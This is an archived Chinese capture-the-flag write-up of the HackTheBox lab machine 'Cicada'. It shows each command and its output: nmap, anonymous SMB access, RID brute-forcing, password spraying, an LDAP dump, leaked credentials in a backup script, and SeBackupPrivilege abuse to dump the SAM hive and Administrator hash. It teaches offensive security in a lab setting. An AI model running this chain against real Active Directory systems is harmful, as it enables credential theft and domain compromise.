---
title: Machine - Cicada
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2024/12/machine-cicada
published_at: '2024-12-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- HackTheBox
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:3db85eb1db7e45d6e1c7b8894167589e27a6e749669d809c77ea91f65e9a2aea
---

> **原文标题**：Machine - Cicada
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2024/12/machine-cicada>
> **发布日期**：2024-12-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Cicada

## 0x1 nmap

```bash
nmap -A  -v -T5  10.129.6.20

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2024-09-30 23:42:24Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:CICADA-DC.cicada.htb
| Issuer: commonName=CICADA-DC-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-08-22T20:24:16
| Not valid after:  2025-08-22T20:24:16
| MD5:   9ec5:1a23:40ef:b5b8:3d2c:39d8:447d:db65
|_SHA-1: 2c93:6d7b:cfd8:11b9:9f71:1a5a:155d:88d3:4a52:157a
|_ssl-date: TLS randomness does not represent time
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:CICADA-DC.cicada.htb
| Issuer: commonName=CICADA-DC-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-08-22T20:24:16
| Not valid after:  2025-08-22T20:24:16
| MD5:   9ec5:1a23:40ef:b5b8:3d2c:39d8:447d:db65
|_SHA-1: 2c93:6d7b:cfd8:11b9:9f71:1a5a:155d:88d3:4a52:157a
|_ssl-date: TLS randomness does not represent time
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.htb0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:CICADA-DC.cicada.htb
| Issuer: commonName=CICADA-DC-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-08-22T20:24:16
| Not valid after:  2025-08-22T20:24:16
| MD5:   9ec5:1a23:40ef:b5b8:3d2c:39d8:447d:db65
|_SHA-1: 2c93:6d7b:cfd8:11b9:9f71:1a5a:155d:88d3:4a52:157a
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:CICADA-DC.cicada.htb
| Issuer: commonName=CICADA-DC-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-08-22T20:24:16
| Not valid after:  2025-08-22T20:24:16
| MD5:   9ec5:1a23:40ef:b5b8:3d2c:39d8:447d:db65
|_SHA-1: 2c93:6d7b:cfd8:11b9:9f71:1a5a:155d:88d3:4a52:157a
|_ssl-date: TLS randomness does not represent time
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022 (86%)
Aggressive OS guesses: Microsoft Windows Server 2022 (86%)
No exact OS matches for host (test conditions non-ideal).
Uptime guess: 0.012 days (since Tue Oct  1 00:27:21 2024)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=251 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: CICADA-DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2024-09-30T23:43:24
|_  start_date: N/A
|_clock-skew: 7h00m07s

TRACEROUTE (using port 139/tcp)
HOP RTT       ADDRESS
1   674.96 ms 10.10.16.1
2   680.89 ms 10.129.6.20
```

## 0x2 Enumeration

看到上面开了 smb,kerberos,ldap 协议,先手动枚举一下
这里先看了一下 smbshare 然后到 HR 文件夹里面进行查看(无密码就能登录)

```bash
└─$ nxc smb 10.129.1.195 -u 'anonymous' -p ''  --shares
SMB         10.129.1.195    445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:False)
SMB         10.129.1.195    445    CICADA-DC        [+] cicada.htb\anonymous:
SMB         10.129.1.195    445    CICADA-DC        [*] Enumerated shares
SMB         10.129.1.195    445    CICADA-DC        Share           Permissions     Remark
SMB         10.129.1.195    445    CICADA-DC        -----           -----------     ------
SMB         10.129.1.195    445    CICADA-DC        ADMIN$                          Remote Admin
SMB         10.129.1.195    445    CICADA-DC        C$                              Default share
SMB         10.129.1.195    445    CICADA-DC        DEV
SMB         10.129.1.195    445    CICADA-DC        HR              READ
SMB         10.129.1.195    445    CICADA-DC        IPC$            READ            Remote IPC
SMB         10.129.1.195    445    CICADA-DC        NETLOGON                        Logon server share
SMB         10.129.1.195    445    CICADA-DC        SYSVOL                          Logon server share
```

在 HR 文件夹里面有一个 `Notice from HR.txt`,下载下来查看后查看

```bash
smbclient //10.129.1.195/HR -U anonymous

smb: \> ls
.                                   D        0  Thu Mar 14 20:29:09 2024
..                                  D        0  Thu Mar 14 20:21:29 2024
Notice from HR.txt                  A     1266  Thu Aug 29 01:31:48 2024

Dear new hire!

Welcome to Cicada Corp! We're thrilled to have you join our team. As part of our security protocols, it's essential that you change your default password to something unique and secure.

Your default password is: Cicada$M6Corpb*@Lp#nZp!8

To change your password:

1. Log in to your Cicada Corp account** using the provided username and the default password mentioned above.
2. Once logged in, navigate to your account settings or profile settings section.
3. Look for the option to change your password. This will be labeled as "Change Password".
4. Follow the prompts to create a new password**. Make sure your new password is strong, containing a mix of uppercase letters, lowercase letters, numbers, and special characters.
5. After changing your password, make sure to save your changes.

Remember, your password is a crucial aspect of keeping your account secure. Please do not share your password with anyone, and ensure you use a complex password.

If you encounter any issues or need assistance with changing your password, don't hesitate to reach out to our support team at [email protected].

Thank you for your attention to this matter, and once again, welcome to the Cicada Corp team!

Best regards,
Cicada Corp
```

那很合理的密码喷洒一下,但是我们需要先拿个用户,这里可以使用 `--rid-brute`

```bash
└─$ nxc smb 10.129.1.195 -u 'anonymous' -p ''  --rid-brute
SMB         10.129.1.195    445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:False)
SMB         10.129.1.195    445    CICADA-DC        [+] cicada.htb\anonymous:
SMB         10.129.1.195    445    CICADA-DC        498: CICADA\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        500: CICADA\Administrator (SidTypeUser)
SMB         10.129.1.195    445    CICADA-DC        501: CICADA\Guest (SidTypeUser)
SMB         10.129.1.195    445    CICADA-DC        502: CICADA\krbtgt (SidTypeUser)
SMB         10.129.1.195    445    CICADA-DC        512: CICADA\Domain Admins (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        513: CICADA\Domain Users (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        514: CICADA\Domain Guests (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        515: CICADA\Domain Computers (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        516: CICADA\Domain Controllers (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        517: CICADA\Cert Publishers (SidTypeAlias)
SMB         10.129.1.195    445    CICADA-DC        518: CICADA\Schema Admins (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        519: CICADA\Enterprise Admins (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        520: CICADA\Group Policy Creator Owners (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        521: CICADA\Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        522: CICADA\Cloneable Domain Controllers (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        525: CICADA\Protected Users (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        526: CICADA\Key Admins (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        527: CICADA\Enterprise Key Admins (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        553: CICADA\RAS and IAS Servers (SidTypeAlias)
SMB         10.129.1.195    445    CICADA-DC        571: CICADA\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         10.129.1.195    445    CICADA-DC        572: CICADA\Denied RODC Password Replication Group (SidTypeAlias)
SMB         10.129.1.195    445    CICADA-DC        1000: CICADA\CICADA-DC$ (SidTypeUser)
SMB         10.129.1.195    445    CICADA-DC        1101: CICADA\DnsAdmins (SidTypeAlias)
SMB         10.129.1.195    445    CICADA-DC        1102: CICADA\DnsUpdateProxy (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        1103: CICADA\Groups (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        1104: CICADA\john.smoulder (SidTypeUser)
SMB         10.129.1.195    445    CICADA-DC        1105: CICADA\sarah.dantelia (SidTypeUser)
SMB         10.129.1.195    445    CICADA-DC        1106: CICADA\michael.wrightson (SidTypeUser)
SMB         10.129.1.195    445    CICADA-DC        1108: CICADA\david.orelious (SidTypeUser)
SMB         10.129.1.195    445    CICADA-DC        1109: CICADA\Dev Support (SidTypeGroup)
SMB         10.129.1.195    445    CICADA-DC        1601: CICADA\emily.oscars (SidTypeUser)
```

然后把用户名保存下来

```bash
nxc smb 10.129.1.195 -u 'anonymous' -p ''  --rid-brute
cat rid.txt | grep SidTypeUser | awk '{print $6}' | awk -F\\ '{print $2}' > user.txt
```

然后跑一下密码喷洒

```bash
└─$ nxc smb 10.129.1.195 -u user.txt -p 'Cicada$M6Corpb*@Lp#nZp!8'
SMB         10.129.1.195    445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:False)
SMB         10.129.1.195    445    CICADA-DC        [-] cicada.htb\Administrator:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.129.1.195    445    CICADA-DC        [-] cicada.htb\Guest:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.129.1.195    445    CICADA-DC        [-] cicada.htb\krbtgt:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.129.1.195    445    CICADA-DC        [-] cicada.htb\CICADA-DC$:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.129.1.195    445    CICADA-DC        [-] cicada.htb\john.smoulder:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.129.1.195    445    CICADA-DC        [-] cicada.htb\sarah.dantelia:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.129.1.195    445    CICADA-DC        [+] cicada.htb\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8

michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
```

这里直接 evil-winrm 登录是不行的,也说明了那肯定是因为这个用户不是 `remote management` 组的,那这里现在就有两个思路一个是去 `smbshare` 里面看看别的文件夹一个就是跑 `bloodhoundpy`,那我先试试前者会发现这里的账号密码去登录 smbclient 也不行,于是看还有别的服务最后这里用到的 `ldapdomaindump`(`ldapsearch` 也可以)

```bash
ldapdomaindump ldap://10.129.1.195 -u 'cicada.htb\michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8'
```

然后在 `domain_users.html` 找到了另一个账号密码 `david.orelious:aRt$Lp#7t*VQ!3`

![image.png](./images/01.webp)

也可以用这个

```bash
ldapsearch -D 'cicada\michael.wrightson' -w 'Cicada$M6Corpb*@Lp#nZp!8' -H ldap://10.129.1.195 -x -b "CN=Users,DC=cicada,DC=htb" | grep -E "sAMAccountName|description"

rpcclient -U 'michael.wrightson%Cicada$M6Corpb*@Lp#nZp!8' 10.129.1.195
```

然后在这里使用这个账号密码去登陆 smbclient,可以得到 `Backup_script.ps1`

```bash
└─$ smbclient //10.129.1.195/DEV -U david.orelious
Password for [WORKGROUP\david.orelious]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu Mar 14 20:31:39 2024
  ..                                  D        0  Thu Mar 14 20:21:29 2024
  Backup_script.ps1                   A      601  Thu Aug 29 01:28:22 2024

$sourceDirectory = "C:\smb"
$destinationDirectory = "D:\Backup"

$username = "emily.oscars"
$password = ConvertTo-SecureString "Q!3@Lp#M6b*7t*Vt" -AsPlainText -Force
$credentials = New-Object System.Management.Automation.PSCredential($username, $password)
$dateStamp = Get-Date -Format "yyyyMMdd_HHmmss"
$backupFileName = "smb_backup_$dateStamp.zip"
$backupFilePath = Join-Path -Path $destinationDirectory -ChildPath $backupFileName
Compress-Archive -Path $sourceDirectory -DestinationPath $backupFilePath
Write-Host "Backup completed successfully. Backup file saved to: $backupFilePath"
```

可以得到 `emily.oscars:Q!3@Lp#M6b*7t*Vt`
在Windows 中的 `Backup Operators` 组具有特殊权限,允许其成员绕过文件权限来备份和还原文件。该组的成员可以读取系统上的每个文件,包括只有 SYSTEM 或管理员帐户有权访问的文件,例如 SAM、SYSTEM 和 SECURITY 注册表配置单元。这些配置单元包含关键信息,包括 hash。

## 0x3 Shell as Emily Oscars

![image.png](./images/02.webp)

然后查看提权的,发现了开启了 `SeBackupPrivilege`

```bash
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

<https://www.hackingarticles.in/windows-privilege-escalation-sebackupprivilege/>

```powershell
cd C:\
mkdir zzz
reg save hklm\sam c:\zzz\sam
reg save hklm\system c:\zzz\system
```

```bash
└─$ pypykatz registry --sam sam system
WARNING:pypykatz:SECURITY hive path not supplied! Parsing SECURITY will not work
WARNING:pypykatz:SOFTWARE hive path not supplied! Parsing SOFTWARE will not work
============== SYSTEM hive secrets ==============
CurrentControlSet: ControlSet001
Boot Key: 3c2b033757a49110a9ee680b46e8d620
============== SAM hive secrets ==============
HBoot Key: a1c299e572ff8c643a857d3fdb3e5c7c10101010101010101010101010101010
Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b87e7c93a3e8a0ea4a581937016f341:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

![image.png](./images/03.webp)

Hashes

```
HBoot Key: a1c299e572ff8c643a857d3fdb3e5c7c10101010101010101010101010101010
Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b87e7c93a3e8a0ea4a581937016f341:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```
